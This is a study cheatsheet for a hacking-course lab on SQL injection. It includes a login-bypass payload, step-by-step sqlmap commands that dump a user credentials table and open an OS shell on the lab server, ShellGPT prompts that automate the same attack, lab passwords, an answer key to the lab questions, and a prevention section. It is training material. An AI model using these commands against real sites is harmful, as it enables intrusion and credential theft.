# SQL INJECTION - ULTIMATE MIND MAP CHEATSHEET

---

## 🌳 THE BIG PICTURE

```
SQL INJECTION
│
├── WHAT? → Injecting malicious SQL code into web application inputs
├── WHY?  → Access, steal, modify, or delete database data
├── HOW?  → Put SQL commands where the app expects normal text
│
├── WHAT IS SQL?
│   ├── Structured Query Language
│   ├── Language used to talk to databases
│   ├── SELECT, INSERT, UPDATE, DELETE commands
│   ├── Every website with a database uses SQL
│   └── Examples: MySQL, MSSQL, PostgreSQL, Oracle
│
├── WHY IT WORKS:
│   ├── Application doesn't validate user input properly
│   ├── User input goes directly into SQL query
│   ├── Attacker's input becomes part of the query
│   └── Database executes attacker's commands
│
├── SIMPLE ANALOGY:
│   ├── Imagine a form asking for your name
│   ├── Normal input: "John"
│   ├── SQL injection: "John' OR '1'='1"
│   ├── The database reads this as a COMMAND
│   ├── Instead of just looking up John
│   └── It returns ALL users (because 1=1 is always true)
│
├── WHAT ATTACKERS CAN DO:
│   ├── Bypass login (no password needed)
│   ├── Read entire database
│   ├── Steal all usernames and passwords
│   ├── Modify or delete data
│   ├── Execute system commands
│   └── Take full control of server
│
└── THREE TYPES OF SQL INJECTION:
    │
    ├── 1. IN-BAND SQL INJECTION
    │   ├── Most common type
    │   ├── Same channel for attack AND results
    │   ├── Attacker sends query → gets result on same page
    │   └── Subtypes: Error-based, UNION-based
    │
    ├── 2. BLIND/INFERENTIAL SQL INJECTION
    │   ├── No error messages shown
    │   ├── No direct data output
    │   ├── Attacker asks TRUE/FALSE questions
    │   ├── Infers data from application behavior
    │   └── Subtypes: Boolean-based, Time-based
    │
    └── 3. OUT-OF-BAND SQL INJECTION
        ├── Uses DIFFERENT channel for results
        ├── Email, DNS, file system
        ├── Used when in-band methods don't work
        └── Less common but powerful
```

---

## 🖥️ LAB ENVIRONMENT MAP

```
NETWORK: 10.10.1.0/24
│
├── 🟥 Parrot Security (10.10.1.13)
│   ├── Login: attacker / toor
│   ├── Role: ATTACKER in all labs
│   ├── Tools: sqlmap, ShellGPT, Firefox
│   └── Used in: Lab 1, Lab 3
│
├── 🟦 Windows Server 2019 (10.10.1.19)
│   ├── Login: Administrator / Pa$$w0rd
│   ├── Hosts: www.moviescope.com
│   ├── Database: MSSQL
│   ├── Tools: OWASP ZAP
│   └── Used in: Lab 2
│
└── TARGET WEBSITE:
    ├── URL: http://www.moviescope.com
    ├── Login page: http://www.moviescope.com
    ├── Profile page: viewprofile.aspx?id=1
    ├── Known credentials: sam / test
    ├── Database: moviescope
    ├── Table: User_Login
    ├── Columns: Uname, password
    └── Technology: ASP.NET + MSSQL
```

---

## 🔑 SQL INJECTION CONCEPTS EXPLAINED

### How Normal Login Works
```
NORMAL LOGIN:
│
├── User types: Username = sam, Password = test
│
├── Application creates SQL query:
│   └── SELECT * FROM users WHERE username='sam' AND password='test'
│
├── Database checks:
│   ├── Is there a user "sam" with password "test"?
│   └── YES → Login successful
│
└── User gets access to their account
```

### How SQL Injection Works
```
SQL INJECTION LOGIN:
│
├── Attacker types: Username = ' OR '1'='1' --
│                   Password = anything
│
├── Application creates SQL query:
│   └── SELECT * FROM users WHERE username='' OR '1'='1' --'
│       AND password='anything'
│
├── What the database sees:
│   ├── username='' → false
│   ├── OR '1'='1' → ALWAYS TRUE
│   ├── -- → everything after this is a COMMENT (ignored)
│   └── Result: condition is TRUE
│
├── Database returns ALL users
│
└── Attacker gets in WITHOUT valid credentials!
```

### What Can Be Done After Injection
```
POSSIBLE ATTACKS:
│
├── Authentication Bypass → Login without password
├── Authorization Bypass → Change access levels
├── Information Disclosure → Read all data
├── Data Integrity → Modify/deface data
├── Data Availability → Delete data/logs
└── Remote Code Execution → Run OS commands
```

---

## 📘 LAB 1: PERFORM SQL INJECTION ATTACKS

### 🔴 TASK 1: SQL INJECTION USING SQLMAP

#### WHAT IS SQLMAP
```
SQLMAP:
│
├── WHAT? → Automated SQL injection tool
├── PURPOSE → Detect and exploit SQL injection flaws
├── TYPE → Open-source, command-line tool
│
├── WHAT IT CAN DO:
│   ├── Detect SQL injection vulnerabilities
│   ├── Fingerprint database type and version
│   ├── Extract database names
│   ├── Extract table names
│   ├── Extract column names
│   ├── Dump all data from tables
│   ├── Read/write files on server
│   ├── Execute OS commands
│   └── Get interactive OS shell
│
├── TECHNIQUES IT USES:
│   ├── Boolean-based blind
│   ├── Time-based blind
│   ├── Error-based
│   ├── UNION query-based
│   ├── Stacked queries
│   └── Out-of-band
│
└── SIMPLE ANALOGY:
    ├── Like a master lockpick
    ├── You give it a door (URL)
    ├── It tries every key (injection technique)
    └── Opens the door (extracts data)
```

#### HOW - Step by Step (COMPLETE WALKTHROUGH)
```
Machine: Parrot Security (10.10.1.13)
Target: www.moviescope.com
│
├── PHASE 1: GET THE COOKIE (Authentication)
│   │
│   ├── WHY? → We need to be logged in to access the
│   │          vulnerable page (viewprofile.aspx)
│   │
│   ├── STEP 1: Open Firefox
│   │   └── Go to: http://www.moviescope.com
│   │
│   ├── STEP 2: Login
│   │   ├── Username: sam
│   │   ├── Password: test
│   │   └── Click Login
│   │
│   ├── STEP 3: Navigate to vulnerable page
│   │   ├── Click "View Profile" tab
│   │   └── Note the URL: viewprofile.aspx?id=1
│   │       (The ?id=1 parameter is the injection point!)
│   │
│   ├── STEP 4: Get cookie value
│   │   ├── Right-click on page → Inspect (Q)
│   │   ├── Click Console tab
│   │   ├── Type: document.cookie
│   │   ├── Press Enter
│   │   └── COPY the cookie value
│   │
│   └── Cookie example: mloginx=value123abc...
│       (Your cookie will be different)
│
│
├── PHASE 2: ENUMERATE DATABASES
│   │
│   ├── STEP 5: Open Terminal
│   │   ├── sudo su
│   │   └── Password: toor
│   │
│   ├── STEP 6: Run sqlmap to find databases
│   │   └── sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1"
│   │       --cookie="[your cookie value]" --dbs
│   │   │
│   │   ├── -u → target URL with injectable parameter
│   │   ├── --cookie → authentication cookie
│   │   └── --dbs → enumerate all databases
│   │
│   ├── STEP 7: Answer prompts
│   │   ├── "Skip test payloads for other DBMSes?" → Y
│   │   ├── "Include all tests for Microsoft SQL Server?" → Y
│   │   └── Any other prompts → Y
│   │
│   └── RESULT: List of databases found
│       ├── moviescope ← our target
│       ├── master
│       ├── model
│       ├── msdb
│       └── tempdb
│
│
├── PHASE 3: ENUMERATE TABLES
│   │
│   ├── STEP 8: Get tables from moviescope database
│   │   └── sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1"
│   │       --cookie="[cookie]" -D moviescope --tables
│   │   │
│   │   ├── -D moviescope → target this specific database
│   │   └── --tables → list all tables
│   │
│   └── RESULT: Tables in moviescope
│       ├── User_Login ← contains credentials!
│       └── (other tables)
│
│
├── PHASE 4: DUMP TABLE DATA
│   │
│   ├── STEP 9: Extract all data from User_Login
│   │   └── sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1"
│   │       --cookie="[cookie]" -D moviescope -T User_Login --dump
│   │   │
│   │   ├── -T User_Login → target this specific table
│   │   └── --dump → extract all data
│   │
│   └── RESULT: Complete user credentials!
│       ┌──────────┬────────────┐
│       │ Uname    │ password   │
│       ├──────────┼────────────┤
│       │ sam      │ test       │
│       │ john     │ qwerty     │
│       │ steve    │ password   │
│       │ lee      │ apple      │
│       └──────────┴────────────┘
│       ALL PASSWORDS IN PLAIN TEXT!
│
│
├── PHASE 5: VERIFY STOLEN CREDENTIALS
│   │
│   ├── STEP 10: Login as another user
│   │   ├── Go back to Firefox
│   │   ├── Click Logout
│   │   ├── Login with: john / qwerty
│   │   └── SUCCESS! Logged in as John!
│   │
│   └── PROVED: Credentials are real and working
│
│
└── PHASE 6: GET OS SHELL (Advanced)
    │
    ├── STEP 11: Request OS shell
    │   └── sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1"
    │       --cookie="[cookie]" --os-shell
    │   │
    │   └── --os-shell → get interactive OS shell
    │
    ├── STEP 12: Answer prompts → Y
    │
    ├── STEP 13: Run commands on server
    │   ├── hostname → shows server name
    │   ├── TASKLIST → shows running processes
    │   ├── help → shows available commands
    │   └── (Any Windows command works!)
    │
    └── RESULT: Full command execution on server!
        └── You have CONTROL of the server!
```

#### SQLMAP COMMANDS REFERENCE
```bash
# STEP 1: Enumerate all databases
sqlmap -u "URL?id=1" --cookie="cookie_value" --dbs

# STEP 2: Enumerate tables in specific database
sqlmap -u "URL?id=1" --cookie="cookie_value" -D database_name --tables

# STEP 3: Dump data from specific table
sqlmap -u "URL?id=1" --cookie="cookie_value" -D database_name -T table_name --dump

# STEP 4: Get OS shell
sqlmap -u "URL?id=1" --cookie="cookie_value" --os-shell
```

#### SQLMAP FLAGS EXPLAINED
```
FLAG          │ MEANING
──────────────┼──────────────────────────
-u            │ Target URL
--cookie      │ HTTP cookie (for auth)
--dbs         │ Enumerate databases
-D            │ Specify database name
--tables      │ Enumerate tables
-T            │ Specify table name
--dump        │ Extract all data
--columns     │ List columns
-C            │ Specify column name
--os-shell    │ Get OS command shell
--batch       │ Auto-answer all prompts
--level       │ Test level (1-5)
--risk        │ Risk level (1-3)
```

#### SQL INJECTION ATTACK FLOW
```
ATTACKER (Parrot)              WEBSITE              DATABASE (MSSQL)
│                                │                       │
├── Login as sam/test ──────────→│                       │
│   ◄── Cookie received ────────┤                       │
│                                │                       │
├── sqlmap --dbs ──────────────→ │                       │
│                                ├── SQL queries ───────→│
│                                │   ◄── DB list ────────┤
│   ◄── Databases listed ───────┤                       │
│       moviescope, master...    │                       │
│                                │                       │
├── sqlmap -D moviescope        │                       │
│   --tables ──────────────────→│                       │
│                                ├── SQL queries ───────→│
│                                │   ◄── Table list ─────┤
│   ◄── Tables listed ──────────┤                       │
│       User_Login...            │                       │
│                                │                       │
├── sqlmap -T User_Login        │                       │
│   --dump ────────────────────→│                       │
│                                ├── SQL queries ───────→│
│                                │   ◄── All data ───────┤
│   ◄── Credentials dumped ─────┤                       │
│       sam/test                 │                       │
│       john/qwerty              │                       │
│       steve/password           │                       │
│       lee/apple                │                       │
│                                │                       │
├── Login as john/qwerty ──────→│                       │
│   ◄── Welcome john! ──────────┤                       │
│                                │                       │
└── COMPLETE ACCESS!             │                       │
```

---

## 📘 LAB 2: DETECT SQL INJECTION VULNERABILITIES

### 🔴 TASK 1: USING OWASP ZAP

#### WHAT IS OWASP ZAP DOING HERE
```
OWASP ZAP FOR SQL INJECTION DETECTION:
│
├── WHAT? → Automated scanner that FINDS SQL injection points
├── HOW? → Sends test payloads to every input on the website
├── WHY? → Before attackers find vulnerabilities, defenders should
│
├── PROCESS:
│   ├── 1. Spider/crawl entire website
│   ├── 2. Find all input points (forms, parameters, etc.)
│   ├── 3. Send SQL injection test payloads to each
│   ├── 4. Analyze responses for signs of vulnerability
│   └── 5. Report findings with severity levels
│
└── SEVERITY LEVELS:
    ├── 🔴 Red Flag → HIGH risk (SQL Injection found!)
    ├── 🟠 Orange Flag → MEDIUM risk
    ├── 🟡 Yellow Flag → LOW risk
    └── 🔵 Blue Flag → Informational
```

#### HOW - Step by Step
```
Machine: Windows Server 2019 (10.10.1.19)
Target: www.moviescope.com
│
├── STEP 1: Launch OWASP ZAP
│   ├── Search "Zap 2.14.0" in search bar
│   ├── Launch ZAP
│   ├── Select "No, I do not want to persist"
│   └── Click Start
│
├── STEP 2: Start Automated Scan
│   ├── Click "Automated Scan"
│   ├── URL to attack: http://www.moviescope.com
│   └── Click "Attack"
│
├── STEP 3: Wait for scan to complete
│   ├── Spider phase (discovers all pages)
│   └── Active Scan phase (tests for vulnerabilities)
│
├── STEP 4: Review Alerts tab
│   │
│   ├── Expand "SQL Injection" node
│   │   ├── Click on vulnerable URL
│   │   └── See details:
│   │       ├── Risk level
│   │       ├── Confidence level
│   │       ├── Parameter exploited
│   │       ├── Attack payload used
│   │       ├── CWE ID
│   │       └── WASC ID
│   │
│   └── Expand "SQL Injection - MsSQL" node
│       ├── Click on vulnerable URLs
│       └── See specific MSSQL injection details
│
└── STEP 5: Document findings
    ├── Note all vulnerable parameters
    ├── Note risk levels
    ├── Note CWE and WASC IDs
    └── Report to development team
```

#### WHAT OWASP ZAP REPORTS
```
SQL INJECTION FINDING DETAILS:
│
├── Risk: High (Red Flag 🔴)
├── Confidence: Medium/High
├── Parameter: id (the ?id=1 in URL)
├── Attack: payload that triggered the finding
├── CWE ID: 89 (SQL Injection)
├── WASC ID: 19 (SQL Injection)
│
├── CWE-89 EXPLAINED:
│   ├── "Improper Neutralization of Special Elements
│   │    used in an SQL Command"
│   └── Application doesn't sanitize user input
│
└── WASC-19 EXPLAINED:
    ├── Web Application Security Consortium ID
    └── Standard identifier for SQL Injection
```

---

## 📘 LAB 3: SQL INJECTION USING AI

### 🔴 TASK 1: USING ShellGPT

#### WHAT ShellGPT DOES FOR SQL INJECTION
```
ShellGPT FOR SQL INJECTION:
│
├── WHAT? → AI generates sqlmap commands for you
├── HOW? → Tell AI what you want in plain English
├── WHY? → Faster, don't need to memorize complex syntax
│
├── PROCESS:
│   ├── 1. Get cookie value (same manual step)
│   ├── 2. Ask ShellGPT to enumerate databases
│   ├── 3. Ask ShellGPT to enumerate tables
│   ├── 4. Ask ShellGPT to dump table data
│   └── 5. AI generates and runs the right command
│
└── SAME RESULT as manual sqlmap, just EASIER
```

#### HOW - Step by Step
```
Machine: Parrot Security (10.10.1.13)
│
├── STEP 1: Setup ShellGPT
│   ├── sudo su (password: toor)
│   ├── bash sgpt.sh
│   └── Enter activation key
│
├── STEP 2: Get cookie (same as Lab 1)
│   ├── Open Firefox → www.moviescope.com
│   ├── Login: sam / test
│   ├── Click View Profile
│   ├── Right-click → Inspect → Console
│   ├── Type: document.cookie
│   └── COPY the cookie value
│
├── STEP 3: Enumerate databases with AI
│   │
│   ├── COMMAND:
│   │   └── sgpt --chat sql --shell "Use sqlmap on target url
│   │       http://www.moviescope.com/viewprofile.aspx?id=1
│   │       with cookie value '[cookie]' and enumerate
│   │       the DBMS databases"
│   ├── Type: E to execute
│   ├── Answer prompts: Y
│   └── RESULT: List of databases
│
├── STEP 4: Enumerate tables with AI
│   │
│   ├── COMMAND:
│   │   └── sgpt --chat sql --shell "Use sqlmap on target url
│   │       http://www.moviescope.com/viewprofile.aspx?id=1
│   │       with cookie value '[cookie]' and enumerate
│   │       the tables pertaining to moviescope database"
│   ├── Type: E to execute
│   └── RESULT: List of tables
│
├── STEP 5: Dump User_Login table with AI
│   │
│   ├── COMMAND:
│   │   └── sgpt --chat sql --shell "Use sqlmap on target url
│   │       http://www.moviescope.com/viewprofile.aspx?id=1
│   │       with cookie value '[cookie]' and retrieve
│   │       User_Login table contents from moviescope database"
│   ├── Type: E to execute
│   └── RESULT: All usernames and passwords!
│
└── STEP 6: Verify credentials
    ├── Open Firefox → www.moviescope.com
    ├── Logout
    ├── Login with: steve / password
    └── SUCCESS! Logged in as Steve!
```

---

## 📋 ALL COMMANDS IN ONE PLACE

### Getting Cookie Value
```javascript
// In browser Console (F12 → Console):
document.cookie
// Copy the output
```

### SQLmap Commands
```bash
# Become root
sudo su
# Password: toor

# === STEP 1: Find all databases ===
sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" \
  --cookie="[cookie_value]" --dbs

# === STEP 2: Find tables in database ===
sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" \
  --cookie="[cookie_value]" -D moviescope --tables

# === STEP 3: Dump table data ===
sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" \
  --cookie="[cookie_value]" -D moviescope -T User_Login --dump

# === STEP 4: Get OS shell ===
sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" \
  --cookie="[cookie_value]" --os-shell

# === Inside OS shell ===
hostname     # Get server name
TASKLIST     # List running processes
help         # List available commands
```

### ShellGPT Commands
```bash
# Setup
bash sgpt.sh
# Enter activation key

# Enumerate databases
sgpt --chat sql --shell "Use sqlmap on target url http://www.moviescope.com/viewprofile.aspx?id=1 with cookie value '[cookie]' and enumerate the DBMS databases"

# Enumerate tables
sgpt --chat sql --shell "Use sqlmap on target url http://www.moviescope.com/viewprofile.aspx?id=1 with cookie value '[cookie]' and enumerate the tables pertaining to moviescope database"

# Dump table data
sgpt --chat sql --shell "Use sqlmap on target url http://www.moviescope.com/viewprofile.aspx?id=1 with cookie value '[cookie]' and retrieve User_Login table contents from moviescope database"
```

---

## 📊 DATABASE STRUCTURE DISCOVERED

```
MSSQL SERVER
│
├── Database: moviescope
│   │
│   └── Table: User_Login
│       │
│       ├── Column: Uname (usernames)
│       └── Column: password (passwords)
│
│       ┌──────────┬────────────┐
│       │ Uname    │ password   │
│       ├──────────┼────────────┤
│       │ sam      │ test       │
│       │ john     │ qwerty     │
│       │ steve    │ password   │
│       │ lee      │ apple      │
│       └──────────┴────────────┘
│
├── Database: master (system)
├── Database: model (system)
├── Database: msdb (system)
└── Database: tempdb (system)
```

---

## ❓ ANSWERS TO ALL QUESTIONS

```
Q 15.1.1.1 → Password for username steve?
ANSWER: password

Q 15.2.1.1 → CWE ID of SQL injection vulnerability?
ANSWER: 89

Q 15.2.1.2 → WASC ID of SQL injection vulnerability?
ANSWER: 19

Q 15.3.1.1 → Password of user lee?
ANSWER: apple
```

---

## 🧩 HOW ALL LABS CONNECT

```
COMPLETE SQL INJECTION PROCESS:
│
├── LAB 1: PERFORM THE ATTACK (sqlmap)
│   ├── Login → Get cookie → Find injection point
│   ├── Enumerate databases → tables → dump data
│   ├── Extract ALL usernames and passwords
│   ├── Verify by logging in as other users
│   ├── Get OS shell for full server control
│   └── LESSON: How devastating SQL injection can be
│
├── LAB 2: DETECT THE VULNERABILITY (OWASP ZAP)
│   ├── Automated scanning of entire website
│   ├── Identifies SQL injection points
│   ├── Reports with CWE and WASC IDs
│   ├── Severity levels (High = Red)
│   └── LESSON: How to find SQLi before attackers do
│
└── LAB 3: AI-ASSISTED ATTACK (ShellGPT)
    ├── Same attack as Lab 1
    ├── But AI generates the commands
    ├── Faster and easier
    └── LESSON: AI makes attacks more accessible

PROGRESSION:
Manual Attack → Automated Detection → AI-Assisted Attack
```

---

## 🔄 THE COMPLETE ATTACK CHAIN VISUAL

```
                    SQL INJECTION ATTACK LIFECYCLE

    ┌──────────────────────────────────────────────────────┐
    │                                                      │
    │  1. RECONNAISSANCE                                   │
    │     ├── Find website with login                      │
    │     ├── Identify injectable parameters (?id=1)       │
    │     └── Get authentication cookie                    │
    │                                                      │
    │  2. ENUMERATION                                      │
    │     ├── sqlmap --dbs → Find databases                │
    │     ├── sqlmap --tables → Find tables                │
    │     └── sqlmap --dump → Extract data                 │
    │                                                      │
    │  3. EXPLOITATION                                     │
    │     ├── Read all usernames/passwords                 │
    │     ├── Login as any user                            │
    │     ├── Get OS shell                                 │
    │     └── Execute system commands                      │
    │                                                      │
    │  4. POST-EXPLOITATION                                │
    │     ├── Access sensitive data                        │
    │     ├── Modify database content                      │
    │     ├── Create backdoor accounts                     │
    │     └── Escalate privileges                          │
    │                                                      │
    └──────────────────────────────────────────────────────┘
```

---

## 🛡️ DEFENSE CHEATSHEET

```
HOW TO PREVENT SQL INJECTION:
│
├── CODE-LEVEL DEFENSES:
│   ├── Use PREPARED STATEMENTS (parameterized queries)
│   │   └── User input treated as DATA, not CODE
│   ├── Use STORED PROCEDURES
│   ├── INPUT VALIDATION
│   │   ├── Whitelist allowed characters
│   │   ├── Reject special characters (' " ; --)
│   │   └── Validate data type and length
│   ├── ESCAPE user input
│   │   └── Turn special characters into harmless text
│   └── Use ORM (Object-Relational Mapping)
│       └── Abstracts SQL queries from user input
│
├── DATABASE-LEVEL DEFENSES:
│   ├── Least privilege principle
│   │   └── App account should have MINIMUM permissions
│   ├── Don't store passwords in plain text
│   │   └── Use hashing (bcrypt, SHA-256)
│   ├── Disable unnecessary features
│   │   └── No xp_cmdshell, no OS commands
│   └── Regular database auditing
│
├── APPLICATION-LEVEL DEFENSES:
│   ├── Web Application Firewall (WAF)
│   ├── Error handling (don't show SQL errors)
│   ├── Disable detailed error messages
│   └── Regular security scanning (OWASP ZAP)
│
└── TESTING:
    ├── Regular penetration testing
    ├── Automated vulnerability scanning
    ├── Code review
    └── OWASP Top 10 compliance check
```

---

## 🔑 REMEMBER THESE FOREVER

```
1.  SQL Injection = #1 web application vulnerability
2.  Works because apps DON'T validate user input
3.  document.cookie → gets session cookie in browser
4.  sqlmap = THE tool for automated SQL injection
5.  Attack flow: --dbs → -D db --tables → -T table --dump
6.  --os-shell gives you FULL command line access
7.  Always answer Y to sqlmap prompts (in lab)
8.  CWE-89 = SQL Injection identifier
9.  WASC-19 = SQL Injection identifier
10. OWASP ZAP detects SQLi with automated scanning
11. PLAIN TEXT passwords = catastrophic security failure
12. Prepared statements = #1 defense against SQL injection
13. NEVER put user input directly into SQL queries
14. Cookie is needed because page requires authentication
15. ShellGPT automates sqlmap commands with plain English
```